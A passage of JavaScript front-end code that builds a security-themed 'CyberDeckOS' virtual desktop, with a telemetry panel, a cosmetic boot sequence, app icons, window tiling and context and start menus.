      const addKv = (k, v) => vTrayNetBodyEl.appendChild(SEC.el('div', { className: 'cmd-kv-row' }, [
        SEC.el('span', { className: 'cmd-kv-k', text: k }),
        SEC.el('span', { className: 'cmd-kv-v', text: String(v ?? 'N/A') })
      ]));
      const net = global.FS_HOLO ? global.FS_HOLO.getNetworkState() : { viewerIp: '127.0.0.1', githubIp: '185.199.108.153' };
      const conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
      addKv('STATUS', navigator.onLine ? `ONLINE (${conn?.effectiveType ? conn.effectiveType.toUpperCase() : 'BROADBAND'})` : 'OFFLINE');
      addKv('CLIENT IP', `${net.viewerIp || '127.0.0.1'}`);
      addKv('ISP / ROUTE', net.viewerIsp || (lastScanResult?.network?.isp) || 'Localhost / Direct ISP');
      addKv('UPSTREAM', `FuturisticSoftwares -> ${net.githubIp || '185.199.108.153'}`);
      const nics = hostAuthState.sysinfo?.networkInterfaces || [];
      nics.filter((n) => !n.internal).slice(0, 3).forEach((n) => {
        addKv(n.name.toUpperCase(), `${n.address} • ${n.mac}`);
      });
    }

    const vTrayNetBtn = SEC.el('button', {
      type: 'button',
      id: 'cmd-vtray-net-btn',
      className: 'cmd-vtray-btn',
      title: 'Inspect Wi-Fi, Network Interfaces, IP Address & ISP',
      onClick: (e) => {
        e.stopPropagation();
        vVolPopOpen = false; vTrayVolPopEl.classList.add('is-hidden');
        vNetPopOpen = !vNetPopOpen;
        if (vNetPopOpen) renderVNetPopContent();
        vTrayNetPopEl.classList.toggle('is-hidden', !vNetPopOpen);
        playDeckSfx('tty-key');
      }
    }, [buildHudSvgIcon('vwifi', 'sm', 'emerald'), vTrayNetLbl]);

    const vTrayVolBtn = SEC.el('button', {
      type: 'button',
      id: 'cmd-vtray-vol-btn',
      className: 'cmd-vtray-btn',
      title: 'Adjust CyberDeckOS Audio & Sound FX Volume',
      onClick: (e) => {
        e.stopPropagation();
        vNetPopOpen = false; vTrayNetPopEl.classList.add('is-hidden');
        vVolPopOpen = !vVolPopOpen;
        vTrayVolPopEl.classList.toggle('is-hidden', !vVolPopOpen);
        playDeckSfx('tty-key');
      }
    }, [buildHudSvgIcon('vvol', 'sm', ''), vTrayVolPctLbl]);

    const vBezelResBtn = SEC.el('button', {
      type: 'button',
      id: 'cmd-vscreen-res-btn',
      className: 'cmd-mini-btn',
      text: 'RES: AUTO',
      title: 'Configure Virtual Screen Display Resolution, Scale, Brightness & Conky HUD',
      onClick: () => launchVirtualApp('vdisplay-cfg')
    });

    const vBezelFullBtn = SEC.el('button', {
      type: 'button',
      id: 'cmd-vscreen-full-btn',
      className: 'cmd-mini-btn cmd-mini-btn--ok',
      text: '⛶ FULL MODE',
      title: 'Expand Virtual Screen Display to Full Screen Mode',
      onClick: () => setVDisplayFullscreen(!vDisplayFull)
    });

    const vSnapPreviewEl = SEC.el('div', { className: 'cmd-vsnap-preview', 'aria-hidden': 'true' });
    const vLockTimeEl = SEC.el('div', { className: 'cmd-vlock-time', text: '00:00:00' });
    const vLockScreenEl = SEC.el('div', { id: 'cmd-vlock-screen', className: 'cmd-vlock-screen is-hidden' }, [
      buildHudSvgIcon('vlock', 'lg', 'emerald'),
      vLockTimeEl,
      SEC.el('div', { className: 'cmd-deck-sec-lbl', text: 'CYBERDECK OS // VIRTUAL SCREEN STANDBY LOCK' }),
      SEC.el('button', {
        type: 'button',
        className: 'cmd-mini-btn cmd-mini-btn--ok',
        text: 'UNLOCK CYBERDECK OS ⟫',
        onClick: () => { vLockScreenEl.classList.add('is-hidden'); playDeckSfx('tty-auth-ok'); }
      })
    ]);

    // Authentic Right-Side Transparent Conky Telemetry HUD Panel (Live System, CPU, RAM, Wi-Fi/IP/ISP, Satellites & Threats!)
    const vConkyClock = SEC.el('div', { className: 'cmd-vconky__clock', text: '--:--:--' });
    const vConkyDate = SEC.el('div', { className: 'cmd-vconky__date', text: 'CYBERDECK OS // SYNCING...' });
    const vConkyHostVal = SEC.el('span', { className: 'cmd-vconky__v', text: 'WHITEHATDEV' });
    const vConkyKernelVal = SEC.el('span', { className: 'cmd-vconky__v', text: 'FS-OS CyberDeckOS 6.12' });
    const vConkyUpVal = SEC.el('span', { className: 'cmd-vconky__v', text: 'ONLINE' });
    const vConkyCpuVal = SEC.el('span', { className: 'cmd-vconky__v', text: '--%' });
    const vConkyCpuFill = SEC.el('div', { className: 'cmd-vconky__bar-fill' });
    const vConkyRamVal = SEC.el('span', { className: 'cmd-vconky__v', text: '--%' });
    const vConkyRamFill = SEC.el('div', { className: 'cmd-vconky__bar-fill cmd-vconky__bar-fill--ram' });
    const vConkyWifiVal = SEC.el('span', { className: 'cmd-vconky__v', text: 'ONLINE' });
    const vConkyLanIpVal = SEC.el('span', { className: 'cmd-vconky__v', text: '127.0.0.1' });
    const vConkyIspVal = SEC.el('span', { className: 'cmd-vconky__v', text: 'DIRECT / LOCAL' });
    const vConkySatsVal = SEC.el('span', { className: 'cmd-vconky__v', text: '322 LIVE' });
    const vConkyIocsVal = SEC.el('span', { className: 'cmd-vconky__v', text: '109+ IOCs' });
    const vConkyResVal = SEC.el('span', { className: 'cmd-vconky__v', text: 'AUTO' });

    const conkyRow = (k, valNode) => SEC.el('div', { className: 'cmd-vconky__row' }, [
      SEC.el('span', { className: 'cmd-vconky__k', text: k }),
      valNode
    ]);

    const vConkyCloseMobileBtn = SEC.el('button', {
      type: 'button',
      className: 'cmd-mini-btn cmd-mini-btn--amber cmd-vconky__mclose',
      text: '× CLOSE',
      title: 'Close Mobile CyberConky Overlay',
      onClick: () => vConkyEl.classList.remove('is-mobile-open')
    });
    const vConkyEl = SEC.el('aside', { id: 'cmd-vconky', className: 'cmd-vconky', 'aria-label': 'CyberConky v3.5.2 Live System Telemetry Overlay' }, [
      SEC.el('div', { className: 'cmd-vconky__toprow' }, [
        SEC.el('span', { className: 'cmd-vconky__ver', text: 'CYBERCONKY v3.5.2' }),
        vConkyCloseMobileBtn
      ]),
      vConkyClock,
      vConkyDate,
      SEC.el('div', { className: 'cmd-vconky__sec', text: 'SYSTEM // CYBERDECK OS v12.1' }),
      conkyRow('HOST', vConkyHostVal),
      conkyRow('OS', vConkyKernelVal),
      conkyRow('UPTIME', vConkyUpVal),
      conkyRow('DISPLAY', vConkyResVal),
      SEC.el('div', { className: 'cmd-vconky__sec', text: 'PROCESSOR & MEMORY' }),
      conkyRow('CPU LOAD', vConkyCpuVal),
      SEC.el('div', { className: 'cmd-vconky__bar' }, [vConkyCpuFill]),
      conkyRow('MEMORY', vConkyRamVal),
      SEC.el('div', { className: 'cmd-vconky__bar' }, [vConkyRamFill]),
      SEC.el('div', { className: 'cmd-vconky__sec', text: 'WI-FI & NETWORK' }),
      conkyRow('LINK', vConkyWifiVal),
      conkyRow('IP ADDR', vConkyLanIpVal),
      conkyRow('ISP', vConkyIspVal),
      SEC.el('div', { className: 'cmd-vconky__sec', text: 'ORBITAL & OSINT' }),
      conkyRow('SATELLITES', vConkySatsVal),
      conkyRow('CYBER IOCs', vConkyIocsVal)
    ]);
    const vConkyMobileTxt = SEC.el('span', { text: 'CYBERCONKY v3.5.2 // SYNCING TELEMETRY...' });
    const vConkyMobileBar = SEC.el('button', {
      type: 'button',
      id: 'cmd-vconky-mobile-bar',
      className: 'cmd-vconky-mobile-bar',
      title: 'Tap to open Full CyberConky v3.5.2 Live Telemetry HUD',
      onClick: () => {
        vConkyEl.classList.remove('is-hidden');
        vConkyEl.classList.toggle('is-mobile-open');
        playDeckSfx('tty-key');
      }
    }, [
      SEC.el('span', { className: 'hud-diode hud-diode--emerald' }),
      vConkyMobileTxt,
      SEC.el('span', { className: 'cmd-vconky-mobile-bar__tag', text: 'HUD ▾' })
    ]);

    // Linux / Debian KDE CyberDeckOS Authentic Booting Sequence Overlay
    const vBootLogEl = SEC.el('div', { className: 'cmd-vboot-log' });
    const vBootFillEl = SEC.el('div', { className: 'cmd-vboot-fill' });
    const vBootPctEl = SEC.el('span', { text: '0%' });
    let vBootDoneCb = null;
    function finishVirtualOsBoot() {
      vBootTimers.forEach((t) => clearTimeout(t));
      vBootTimers = [];
      if (vBootProgressTimer) { clearInterval(vBootProgressTimer); vBootProgressTimer = 0; }
      vBootFillEl.style.width = '100%';
      vBootPctEl.textContent = '100% // READY';
      vBootOverlayEl.classList.add('is-hidden');
      const cb = vBootDoneCb;
      vBootDoneCb = null;
      if (typeof cb === 'function') cb();
    }
    const vBootOverlayEl = SEC.el('div', { id: 'cmd-vboot-overlay', className: 'cmd-vboot-overlay is-hidden' }, [
      SEC.el('div', { className: 'cmd-vboot-head' }, [
        SEC.el('div', {}, [
          SEC.el('div', { className: 'cmd-vboot-title', text: 'FUTURISTIC SOFTWARES // CYBERDECK OS v12.0.0 NEON APEX' }),
          SEC.el('div', { className: 'cmd-vboot-sub', text: 'FS-OS VIRTUAL SCREEN DISPLAY // LINUX KERNEL 6.12-CYBERDECK • 21 INTEGRATED TOOLS' })
        ]),
        SEC.el('button', { type: 'button', id: 'cmd-vboot-skip-btn', className: 'cmd-mini-btn cmd-mini-btn--ok', text: 'ENTER DESKTOP ⟫', onClick: () => finishVirtualOsBoot() })
      ]),
      vBootLogEl,
      SEC.el('div', { className: 'cmd-vboot-foot' }, [
        SEC.el('div', { className: 'cmd-vboot-track' }, [vBootFillEl]),
        vBootPctEl
      ])
    ]);

    function playVirtualOsBoot(force, onComplete) {
      if (!force && vOsBootPlayed) {
        if (typeof onComplete === 'function') onComplete();
        return;
      }
      vOsBootPlayed = true;
      vBootTimers.forEach((t) => clearTimeout(t));
      vBootTimers = [];
      if (vBootProgressTimer) { clearInterval(vBootProgressTimer); vBootProgressTimer = 0; }
      vBootLogEl.textContent = '';
      vBootFillEl.style.width = '0%';
      vBootPctEl.textContent = '0% // 3.2s';
      vBootDoneCb = onComplete || null;
      vBootOverlayEl.classList.remove('is-hidden');
      playDeckSfx('tty-boot');

      const bootSteps = [
        ['[    0.000000] GRUB2 // Loading Linux 6.12.14-cyberdeck-amd64 (CyberDeckOS v12.0 NEON APEX)...', false],
        ['[  OK  ]', 'Verified Zero-Leak Integrity Shield & Mounted Virtual RootFS (/dev/cyberdeck0).'],
        ['[  OK  ]', 'Initialized AndroidOS-Style Window Compositor & 6 Live NEON/CyberNEON Themes.'],
        ['[  OK  ]', 'Armed CyberAudit Studio (WebSec/Headers/TLS), CyberShield 4-Layer Anti-DDoS & CyberTrace OSINT.'],
        ['[  OK  ]', 'Mounted ProxyChains-NG Studio, WireGuard/CloudWARP Hub & Anonymous Multi-Identity Shield.'],
        ['[  OK  ]', 'Synchronized 322 Live CelesTrak 3D Orbital Satellites & MapLibre Real 3D Spherical Earth.'],
        ['[  OK  ]', 'Loaded Live Global Cyber Warfare Feeds (SANS DShield, Feodo C2, PhishStats, Ransomware.live).'],
        ['[  OK  ]', 'Started Conky Real-Time Desktop Telemetry HUD & Localhost Dev CLI Bridge.'],
        ['[  OK  ]', 'CyberDeckOS v12.0.0 NEON APEX Virtual Screen Display READY.']
      ];

      const totalBootMs = 3200;
      const stepDelay = Math.floor((totalBootMs - 300) / bootSteps.length);
      const startBootTs = performance.now();

      vBootProgressTimer = setInterval(() => {
        if (vBootOverlayEl.classList.contains('is-hidden')) {
          clearInterval(vBootProgressTimer);
          vBootProgressTimer = 0;
          return;
        }
        const elapsed = performance.now() - startBootTs;
        const pct = Math.min(100, Math.round((elapsed / totalBootMs) * 100));
        const remSec = Math.max(0, (totalBootMs - elapsed) / 1000).toFixed(1);
        vBootFillEl.style.width = `${pct}%`;
        vBootPctEl.textContent = `${pct}% // ${remSec}s`;
      }, 50);

      bootSteps.forEach((step, idx) => {
        const tid = setTimeout(() => {
          if (step[1] === false) {
            vBootLogEl.appendChild(SEC.el('div', { className: 'cmd-vboot-ln', text: step[0] }));
          } else {
            vBootLogEl.appendChild(SEC.el('div', { className: 'cmd-vboot-ln' }, [
              SEC.el('span', { className: 'cmd-vboot-ok', text: step[0] }),
              SEC.el('span', { text: step[1] })
            ]));
          }
          vBootLogEl.scrollTop = vBootLogEl.scrollHeight;
          playDeckSfx('tty-key');
        }, idx * stepDelay);
        vBootTimers.push(tid);
      });
      vBootTimers.push(setTimeout(() => {
        playDeckSfx('tty-auth-ok');
        finishVirtualOsBoot();
      }, totalBootMs));
    }

    const vDesktopEl = SEC.el('div', { className: 'cmd-vscreen-desktop', dataset: { vwall: vDispCfg.theme || 'neon-apex' } }, [
      vBgLayerEl,
      vSnapPreviewEl,
      vConkyEl,
      SEC.el('div', { className: 'cmd-vscreen-watermark' }, [
        SEC.el('div', { text: `CYBERDECK OS // FS-OS VIRTUAL MONITOR-01 // v${deckManifest.version || '12.0.0'} NEON APEX` }),
        SEC.el('div', { text: 'RIGHT-CLICK DESKTOP FOR OS MENU • DRAG WINDOWS TO EDGES TO MAGNETIC-SNAP' })
      ])
    ]);
    const vStageEl = SEC.el('div', { className: 'cmd-vscreen-stage' }, [vDesktopEl]);

    let vBezelThemeSelect = null;
    function applyVDisplayConfigToDom() {
      const resObj = VDISP_RESOLUTIONS.find((r) => r.id === vDispCfg.resolution) || VDISP_RESOLUTIONS[0];
      vBezelResBtn.textContent = `RES: ${resObj.id.toUpperCase()}`;
      vConkyResVal.textContent = resObj.id === 'auto'
        ? `${Math.round(vDesktopEl.offsetWidth || global.innerWidth)}×${Math.round(vDesktopEl.offsetHeight || global.innerHeight)}`
        : `${resObj.id} (${vDispCfg.scale}%)`;
      vConkyEl.classList.toggle('is-hidden', !vDispCfg.showConky);
      if (vDesktopEl && !vDesktopEl.classList.contains('has-custom-bg')) {
        vDesktopEl.dataset.vwall = vDispCfg.theme || 'neon-apex';
      }
      if (typeof vDisplayEl !== 'undefined' && vDisplayEl) {
        vDisplayEl.dataset.vtrans = vDispCfg.transition || 'android';
      }
      if (vBezelThemeSelect) {
        vBezelThemeSelect.value = vDispCfg.theme || 'neon-apex';
      }

      const filters = [
        `brightness(${vDispCfg.brightness}%)`,
        `contrast(${vDispCfg.contrast}%)`
      ];
      if (vDispCfg.nightLight) filters.push('sepia(24%) saturate(112%)');
      vDesktopEl.style.filter = filters.join(' ');
      vDesktopEl.style.fontSize = `${vDispCfg.scale}%`;

      if (resObj.w > 0 && resObj.h > 0 && vStageEl) {
        const sr = vStageEl.getBoundingClientRect();
        const availW = Math.max(480, sr.width || global.innerWidth - 16);
        const availH = Math.max(300, sr.height || global.innerHeight - 90);
        const aspect = resObj.w / resObj.h;
        let targetW = availW;
        let targetH = Math.round(targetW / aspect);
        if (targetH > availH) {
          targetH = availH;
          targetW = Math.round(targetH * aspect);
        }
        vStageEl.classList.add('has-fixed-res');
        vDesktopEl.style.width = `${targetW}px`;
        vDesktopEl.style.height = `${targetH}px`;
      } else {
        vStageEl.classList.remove('has-fixed-res');
        vDesktopEl.style.width = '100%';
        vDesktopEl.style.height = '100%';
      }
      if (vOpenWindows.has('vworld') && global.FS_WORLD && typeof global.FS_WORLD.resize === 'function') {
        setTimeout(() => global.FS_WORLD.resize(), 90);
      }
    }

    const isVAdmin = () => Boolean(terminalUnlocked && getTerminalRole() === 'admin');
    const VISITOR_ALLOWED_VAPPS = new Set([
      'vbrowser', 'vcctv', 'vanon', 'vleak', 'vworld', 'vwof',
      'vpad', 'vcalc', 'vdisplay-cfg', 'vcontrol', 'vmanual',
      'vhud-sysmon', 'vhud-sats'
    ]);

    const V_APP_DEFS = [
      { id: 'vbrowser', ver: 'v4.0', tone: 'emerald', label: 'CyberBrowser', cat: 'app', w: 940, h: 560 },
      { id: 'vcctv', ver: 'v3.6', tone: 'emerald', label: 'Cyber CCTV', cat: 'sec', w: 920, h: 570 },
      { id: 'vanon', ver: 'v3.8', tone: 'amber', label: 'Anon Shield', cat: 'sec', w: 620, h: 450 },
      { id: 'vleak', ver: 'v3.4', tone: 'amber', label: 'My Leak Check', cat: 'sec', w: 680, h: 470 },
      { id: 'vworld', ver: 'v9.8', tone: 'emerald', label: 'WORLD 3D', cat: 'hud', w: 980, h: 580 },
      { id: 'vwof', ver: 'v1.0', tone: 'amber', label: 'Wall of Fame', cat: 'app', w: 860, h: 540 },
      { id: 'vaudit', ver: 'v3.2', tone: 'emerald', label: 'CyberAudit', cat: 'sec', w: 680, h: 460 },
      { id: 'vshield', ver: 'v3.2', tone: 'danger', label: 'Anti-DDoS', cat: 'sec', w: 660, h: 450 },
      { id: 'vdfir', ver: 'v3.3', tone: 'emerald', label: 'DFIR Case Lab', cat: 'sec', w: 720, h: 490 },
      { id: 'vtrace', ver: 'v3.1', tone: 'amber', label: 'CyberTrace', cat: 'sec', w: 640, h: 440 },
      { id: 'vproxy', ver: 'v3.1', tone: '', label: 'ProxyChains', cat: 'sec', w: 620, h: 440 },
      { id: 'vvpn', ver: 'v3.1', tone: 'emerald', label: 'VPN / WG', cat: 'sec', w: 600, h: 430 },
      { id: 'vpwsh', ver: 'v7.5', tone: 'emerald', label: 'PowerShell', cat: 'app', w: 680, h: 430 },
      { id: 'vfiles', ver: 'v3.1', tone: '', label: 'File System', cat: 'app', w: 540, h: 370 },
      { id: 'vapps', ver: 'v3.1', tone: '', label: 'PC Programs', cat: 'app', w: 540, h: 370 },
      { id: 'vweb', ver: 'v3.1', tone: '', label: 'Net Scanner', cat: 'app', w: 560, h: 390 },
      { id: 'vcontrol', ver: 'v3.2', tone: '', label: 'Control Ctr', cat: 'app', w: 580, h: 470 },
      { id: 'vmanual', ver: 'v3.1', tone: 'emerald', label: 'Field Manual', cat: 'app', w: 640, h: 450 },
      { id: 'vpad', ver: 'v3.1', tone: '', label: 'CyberPad', cat: 'app', w: 500, h: 350 },
      { id: 'vcalc', ver: 'v3.1', tone: 'amber', label: 'Sci-Calc', cat: 'app', w: 320, h: 380 },
      { id: 'vtaskmgr', ver: 'v3.1', tone: 'emerald', label: 'Task Mgr', cat: 'app', w: 520, h: 370 },
      { id: 'vdisplay-cfg', ver: 'v3.2', tone: 'amber', label: 'Display Res', cat: 'app', w: 500, h: 430 },
      { id: 'vhud-sysmon', ver: 'v3.5', tone: '', label: 'SysMon HUD', cat: 'hud', w: 480, h: 340 },
      { id: 'vhud-threats', ver: 'v3.2', tone: 'danger', label: 'Threats HUD', cat: 'hud', w: 560, h: 370 },
      { id: 'vhud-sats', ver: 'v3.2', tone: '', label: 'Sats HUD', cat: 'hud', w: 500, h: 350 },
      { id: 'vhud-security', ver: 'v3.2', tone: 'emerald', label: 'Shield HUD', cat: 'hud', w: 490, h: 350 }
    ];

    const V_WORLD_TOOLS = [
      { tool: 'warfare', mode: 'cyber-warfare-dark', label: 'Cyber Warfare 3D' },
      { tool: 'incidents', mode: 'satellite-3d', label: 'Live Incidents' },
      { tool: 'gov', mode: 'satellite-3d', label: 'Live Sites / Gov' },
      { tool: 'archive', mode: 'satellite-3d', label: 'Cyber Archive' },
      { tool: 'search', mode: 'satellite-3d', label: 'Global OSINT Search' },
      { tool: 'scanner', mode: 'satellite-3d', label: 'Deep URL Scanner' },
      { tool: 'analytics', mode: 'satellite-3d', label: 'Threat Analytics' },
      { tool: 'reports', mode: 'satellite-3d', label: 'Incident Reports' },
      { tool: 'layers', mode: 'satellite-3d', label: 'OSINT Map Layers' }
    ];

    let pendingVWorldOpts = null;
    function launchVirtualWorldTool(toolId, mapMode) {
      pendingVWorldOpts = { mode: mapMode || 'satellite-3d', tool: toolId || '' };
      if (vOpenWindows.has('vworld')) {
        const w = launchVirtualApp('vworld');
        if (global.FS_WORLD && typeof global.FS_WORLD.openEmbeddedWorldTool === 'function' && toolId) {
          setTimeout(() => global.FS_WORLD.openEmbeddedWorldTool(toolId), 120);
        }
        return w;
      }
      return launchVirtualApp('vworld');
    }

    const vDesktopIconsEl = SEC.el('div', { className: 'cmd-vdesktop-icons' }, V_APP_DEFS.map((app) =>
      SEC.el('button', {
        type: 'button',
        className: 'cmd-vicon',
        dataset: { vicon: app.id },
        title: `Launch ${app.label} ${app.ver || ''} inside FS-OS Virtual Screen Display`,
        onClick: () => launchVirtualApp(app.id)
      }, [
        buildHudSvgIcon(app.id, '', app.tone),
        SEC.el('span', { className: 'cmd-vicon__lbl', text: app.label }),
        SEC.el('span', { className: 'cmd-vicon__ver', text: app.ver || 'v3.1' })
      ])
    ));
    vDesktopEl.appendChild(vConkyMobileBar);
    vDesktopEl.appendChild(vDesktopIconsEl);

    function tileVirtualWindows() {
      const openList = Array.from(vOpenWindows.values()).filter((w) => !w.minimized);
      if (!openList.length) return;
      const dRect = vDesktopEl.getBoundingClientRect();
      const deskW = Math.max(460, dRect.width || 760);
      const deskH = Math.max(300, dRect.height || 460);
      const leftPad = 100;
      const availW = Math.max(320, deskW - leftPad - 10);
      const cols = openList.length === 1 ? 1 : 2;
      const rows = Math.ceil(openList.length / cols);
      const cw = Math.floor((availW - (cols - 1) * 8) / cols);
      const ch = Math.floor((deskH - 16 - (rows - 1) * 8) / rows);
      openList.forEach((w, idx) => {
        w.maximized = false;
        w.el.classList.remove('is-maximized');
        const col = idx % cols;
        const row = Math.floor(idx / cols);
        w.el.style.left = `${leftPad + col * (cw + 8)}px`;
        w.el.style.top = `${8 + row * (ch + 8)}px`;
        w.el.style.width = `${cw}px`;
        w.el.style.height = `${ch}px`;
        if (w.id === 'vworld' && global.FS_WORLD && typeof global.FS_WORLD.resize === 'function') {
          setTimeout(() => global.FS_WORLD.resize(), 80);
        }
      });
      playDeckSfx('tty-exec');
    }

    function minimizeAllVirtualWindows() {
      vOpenWindows.forEach((w) => {
        w.minimized = true;
        w.el.classList.add('is-minimized');
      });
      renderVTaskbarPills();
      playDeckSfx('close');
    }

    // Real Virtual OS Right-Click Desktop Context Menu (With ALL WORLD Tools, Display Resolution, Conky & Linux Reboot!)
    const vCtxMenuEl = SEC.el('div', { id: 'cmd-vctx-menu', className: 'cmd-vctx-menu is-hidden' }, [
      SEC.el('button', { type: 'button', className: 'cmd-vctx-item', onClick: () => { vCtxMenuEl.classList.add('is-hidden'); launchVirtualWorldTool('', 'satellite-3d'); } }, [buildHudSvgIcon('vworld', 'sm', 'emerald'), SEC.el('span', { text: 'Open WORLD 3D (Real 3D Earth)' })]),
      SEC.el('button', { type: 'button', className: 'cmd-vctx-item', onClick: () => { vCtxMenuEl.classList.add('is-hidden'); launchVirtualWorldTool('warfare', 'cyber-warfare-dark'); } }, [buildHudSvgIcon('vhud-threats', 'sm', 'danger'), SEC.el('span', { text: 'WORLD: Live Cyber Warfare' })]),
      SEC.el('button', { type: 'button', className: 'cmd-vctx-item', onClick: () => { vCtxMenuEl.classList.add('is-hidden'); launchVirtualWorldTool('incidents', 'satellite-3d'); } }, [buildHudSvgIcon('vweb', 'sm', 'amber'), SEC.el('span', { text: 'WORLD: Live Incidents & Gov' })]),
      SEC.el('button', { type: 'button', className: 'cmd-vctx-item', onClick: () => { vCtxMenuEl.classList.add('is-hidden'); launchVirtualApp('vpwsh'); } }, [buildHudSvgIcon('vpwsh', 'sm', 'emerald'), SEC.el('span', { text: 'New PowerShell / Python / Git CLI' })]),
      SEC.el('button', { type: 'button', className: 'cmd-vctx-item', onClick: () => { vCtxMenuEl.classList.add('is-hidden'); launchVirtualApp('vtaskmgr'); } }, [buildHudSvgIcon('vtaskmgr', 'sm', 'emerald'), SEC.el('span', { text: 'Open OS Task Manager' })]),
      SEC.el('div', { className: 'cmd-vctx-sep' }),
      SEC.el('button', { type: 'button', className: 'cmd-vctx-item', onClick: () => { vCtxMenuEl.classList.add('is-hidden'); launchVirtualApp('vdisplay-cfg'); } }, [buildHudSvgIcon('vdisplay-cfg', 'sm', 'amber'), SEC.el('span', { text: 'Display Resolution & Adjustments' })]),
      SEC.el('button', { type: 'button', className: 'cmd-vctx-item', onClick: () => { vCtxMenuEl.classList.add('is-hidden'); vBgStudioOpen = true; vBgStudioEl.classList.remove('is-hidden'); } }, [buildHudSvgIcon('vbg', 'sm', ''), SEC.el('span', { text: 'Change Background (.MP4 / .PNG / .JPG)' })]),
      SEC.el('button', { type: 'button', className: 'cmd-vctx-item', onClick: () => { vCtxMenuEl.classList.add('is-hidden'); vDispCfg.showConky = !vDispCfg.showConky; saveVDispCfg(); applyVDisplayConfigToDom(); } }, [buildHudSvgIcon('vhud-sysmon', 'sm', ''), SEC.el('span', { text: 'Toggle Right-Side Conky HUD' })]),
      SEC.el('button', { type: 'button', className: 'cmd-vctx-item', onClick: () => { vCtxMenuEl.classList.add('is-hidden'); tileVirtualWindows(); } }, [buildHudSvgIcon('vapps', 'sm', ''), SEC.el('span', { text: 'Tile Windows Side-by-Side' })]),
      SEC.el('button', { type: 'button', className: 'cmd-vctx-item', onClick: () => { vCtxMenuEl.classList.add('is-hidden'); minimizeAllVirtualWindows(); } }, [buildHudSvgIcon('vfiles', 'sm', ''), SEC.el('span', { text: 'Show Desktop (Minimize All)' })]),
      SEC.el('div', { className: 'cmd-vctx-sep' }),
      SEC.el('button', { type: 'button', className: 'cmd-vctx-item', onClick: () => { vCtxMenuEl.classList.add('is-hidden'); setVDisplayFullscreen(!vDisplayFull); } }, [buildHudSvgIcon('vstart', 'sm', ''), SEC.el('span', { text: 'Toggle Full Screen Monitor' })]),
      SEC.el('button', { type: 'button', className: 'cmd-vctx-item', onClick: () => { vCtxMenuEl.classList.add('is-hidden'); resetVDisplaySession(true); } }, [buildHudSvgIcon('vstart', 'sm', 'emerald'), SEC.el('span', { text: 'Reboot CyberDeckOS (Fresh Session)' })]),
      SEC.el('button', { type: 'button', className: 'cmd-vctx-item', onClick: () => { vCtxMenuEl.classList.add('is-hidden'); vLockScreenEl.classList.remove('is-hidden'); } }, [buildHudSvgIcon('vlock', 'sm', 'amber'), SEC.el('span', { text: 'Lock Virtual OS Screen' })])
    ]);
    vDesktopEl.appendChild(vCtxMenuEl);

    vDesktopEl.addEventListener('contextmenu', (e) => {
      if (e.target.closest('.cmd-vwin')) return;
      e.preventDefault();
      e.stopPropagation();
      const dr = vDesktopEl.getBoundingClientRect();
      const mx = Math.max(8, Math.min(dr.width - 240, e.clientX - dr.left));
      const my = Math.max(8, Math.min(dr.height - 340, e.clientY - dr.top));
      vCtxMenuEl.style.left = `${Math.round(mx)}px`;
      vCtxMenuEl.style.top = `${Math.round(my)}px`;
      vCtxMenuEl.classList.remove('is-hidden');
      playDeckSfx('tty-key');
    });

    const vStartSearchInput = SEC.el('input', {
      type: 'search',
      className: 'cmd-vstart-search',
      placeholder: 'Search CyberDeckOS v3.1 apps, OSINT, Anti-DDoS, WireGuard, Manual...'
    });
    const vStartListWrap = SEC.el('div', { className: 'cmd-vstart-list' });
    function renderVStartMenuItems(qStr) {
      const q = String(qStr || '').trim().toLowerCase();
      vStartListWrap.textContent = '';
      const closeStart = () => {
        vStartMenuOpen = false;
        vStartMenuEl.classList.add('is-hidden');
        vStartBtn.classList.remove('is-active');
      };
      const addSection = (title, items, isOk) => {
        const filtered = q ? items.filter((a) => a.label.toLowerCase().includes(q) || a.id.toLowerCase().includes(q)) : items;
        if (!filtered.length) return;
        vStartListWrap.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: title }));
        vStartListWrap.appendChild(SEC.el('div', { className: 'cmd-vstart-grid' }, filtered.map((a) =>
          SEC.el('button', {
            type: 'button',
            className: `cmd-mini-btn${isOk ? ' cmd-mini-btn--ok' : ''}`,
            onClick: () => { closeStart(); launchVirtualApp(a.id); }
          }, [buildHudSvgIcon(a.id, 'sm', a.tone), SEC.el('span', { text: ` ${a.label}` }), SEC.el('span', { className: 'cmd-vver-tag', text: a.ver || 'v3.1' })])
        )));
      };
      addSection('CYBERDECK OS v3.1 // SECURITY, OSINT & DEFENSE APPS', V_APP_DEFS.filter((a) => a.cat === 'sec'), true);
      addSection('WORKSPACE, CONTROL CENTER & DEV CLI', V_APP_DEFS.filter((a) => a.cat === 'app'), false);
      const wtFiltered = q ? V_WORLD_TOOLS.filter((w) => w.label.toLowerCase().includes(q) || w.tool.toLowerCase().includes(q)) : V_WORLD_TOOLS;
      if (wtFiltered.length) {
        vStartListWrap.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: 'WORLD 3D // ALL OSINT & CYBER WARFARE TOOLS' }));
        vStartListWrap.appendChild(SEC.el('div', { className: 'cmd-vstart-grid' }, wtFiltered.map((wt) =>
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn cmd-mini-btn--ok',
            onClick: () => { closeStart(); launchVirtualWorldTool(wt.tool, wt.mode); }
          }, [buildHudSvgIcon('vworld', 'sm', 'emerald'), SEC.el('span', { text: ` ${wt.label}` })])
        )));
      }
      addSection('LIVE TELEMETRY HUD PANEL DRAWERS', V_APP_DEFS.filter((a) => a.cat === 'hud'), false);
    }
    vStartSearchInput.addEventListener('input', () => renderVStartMenuItems(vStartSearchInput.value));
    renderVStartMenuItems('');

    const vStartMenuEl = SEC.el('div', { className: 'cmd-vstart-menu is-hidden' }, [
      vStartSearchInput,
      vStartListWrap,
      SEC.el('div', { className: 'cmd-deck-sec-lbl', text: 'CYBERDECK OS v12.0 SYSTEM CONTROLS' }),
      SEC.el('div', { className: 'cmd-action-row' }, [
        SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '↻ UPDATE GIT/NPM', onClick: () => { vStartMenuOpen = false; vStartMenuEl.classList.add('is-hidden'); runDeckRepoUpdate('all', 'all'); } }),
        SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'CONTROL CTR', onClick: () => { vStartMenuOpen = false; vStartMenuEl.classList.add('is-hidden'); launchVirtualApp('vcontrol'); } }),
